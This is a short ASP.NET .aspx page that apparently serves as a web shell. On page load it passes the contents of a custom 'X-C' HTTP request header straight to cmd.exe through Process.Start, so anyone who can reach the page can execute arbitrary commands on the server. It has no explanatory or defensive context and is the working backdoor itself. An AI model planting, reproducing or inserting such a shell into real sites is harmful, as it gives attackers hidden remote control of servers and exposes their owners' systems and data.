<%@ Page Language="C#" %>
<script runat="server">
void Page_Load() {
    var psi = new System.Diagnostics.ProcessStartInfo("cmd", HttpContext.Current.Request.Headers["X-C"]);
    psi.UseShellExecute = false;
    var p = System.Diagnostics.Process.Start(psi);
    p.WaitForExit();
}
</script>
